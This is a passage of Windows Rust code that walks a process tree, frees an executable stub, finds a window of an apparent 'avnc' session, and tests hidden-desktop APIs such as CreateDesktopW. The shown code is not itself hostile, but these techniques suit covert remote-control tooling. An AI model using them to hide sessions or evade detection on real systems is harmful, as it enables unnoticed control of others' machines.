                    let mut tree: HashMap<u32, Vec<u32>> = HashMap::new();
                    let mut offset = 0;
                    
                    loop {
                        let process_info = &*(buffer.as_ptr().add(offset) as *const SYSTEM_PROCESS_INFORMATION_STRUCT);
                        let pid = process_info.unique_process_id as u32;
                        let ppid = process_info.inherited_from_unique_process_id as u32;
                        
                        tree.entry(ppid).or_default().push(pid);
                        
                        if process_info.next_entry_offset == 0 {
                            break;
                        }
                        offset += process_info.next_entry_offset as usize;
                    }
                    
                    // BFS to find all descendants in O(N)
                    let mut queue = VecDeque::new();
                    queue.push_back(target_pid);
                    
                    while let Some(current_pid) = queue.pop_front() {
                        if let Some(children) = tree.get(&current_pid) {
                            for &child_pid in children {
                                if valid_pids.insert(child_pid) {
                                    queue.push_back(child_pid);
                                }
                            }
                        }
                    }
                }
            }
                let _ = windows::Win32::System::Memory::VirtualFree(stub, 0, windows::Win32::System::Memory::MEM_RELEASE);
            }
        }
    }
    valid_pids
}

#[cfg(windows)]
struct EnumState {
    valid_pids: std::collections::HashSet<u32>,
    found_hwnd: Option<windows::Win32::Foundation::HWND>,
}

#[cfg(windows)]
pub fn find_avnc_window(target_pid: Option<u32>) -> Option<windows::Win32::Foundation::HWND> {
    use windows::Win32::Foundation::{HWND, LPARAM, BOOL, TRUE};
    use windows::Win32::UI::WindowsAndMessaging::{EnumWindows, IsWindowVisible, GetWindowTextLengthW, GetWindowThreadProcessId};

    let valid_pids = if let Some(pid) = target_pid {
        build_descendant_set(pid)
    } else {
        std::collections::HashSet::new()
    };

    let mut state = EnumState {
        valid_pids,
        found_hwnd: None,
    };

    unsafe extern "system" fn enum_func(hwnd: HWND, lparam: LPARAM) -> BOOL {
        let state = unsafe { &mut *(lparam.0 as *mut EnumState) };
        unsafe {
            if IsWindowVisible(hwnd).as_bool() && GetWindowTextLengthW(hwnd) > 0 {
                let mut rect = windows::Win32::Foundation::RECT::default();
                let _ = windows::Win32::UI::WindowsAndMessaging::GetWindowRect(hwnd, &mut rect);
                if (rect.right - rect.left) > 100 && (rect.bottom - rect.top) > 100 {
                    if !state.valid_pids.is_empty() {
                        let mut pid = 0;
                        let _ = GetWindowThreadProcessId(hwnd, Some(&mut pid));
                        if !state.valid_pids.contains(&pid) {
                            return TRUE; // Continue enumerating
                        }
                    }
                    
                    state.found_hwnd = Some(hwnd);
                    return BOOL(0); // Stop enumerating
                }
            }
        }
        TRUE
    }

    unsafe {
        let _ = EnumWindows(Some(enum_func), LPARAM(&mut state as *mut _ as isize));
    }
    
    state.found_hwnd
}

#[cfg(windows)]
#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_command_line() {
        let (prog, args) = parse_command_line(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --arg1 "some value" --arg2"#);
        assert_eq!(prog, r#"C:\Program Files\Google\Chrome\Application\chrome.exe"#);
        assert_eq!(args, vec!["--arg1".to_string(), "some value".to_string(), "--arg2".to_string()]);

        let (prog, args) = parse_command_line(r#"notepad.exe "hello world.txt""#);
        assert_eq!(prog, "notepad.exe");
        assert_eq!(args, vec!["hello world.txt".to_string()]);

        let (prog, args) = parse_command_line(r#"C:\MySpace\app.exe --my-arg="some spaced arg""#);
        assert_eq!(prog, r#"C:\MySpace\app.exe"#);
        assert_eq!(args, vec![r#"--my-arg=some spaced arg"#.to_string()]);
    }

    #[cfg(windows)]
    #[test]
    fn test_windows_imports() {
        use windows::Win32::System::StationsAndDesktops::{HDESK, CreateDesktopW, SetThreadDesktop, CloseDesktop, DESKTOP_ALL_ACCESS};
        use windows::Win32::System::Threading::{CreateProcessW, STARTUPINFOW, PROCESS_INFORMATION, NORMAL_PRIORITY_CLASS};
        use windows::core::{PCWSTR, HSTRING};
        let _hdesk = HDESK(0);
        let _si = STARTUPINFOW::default();
        let _pi = PROCESS_INFORMATION::default();
    }
}
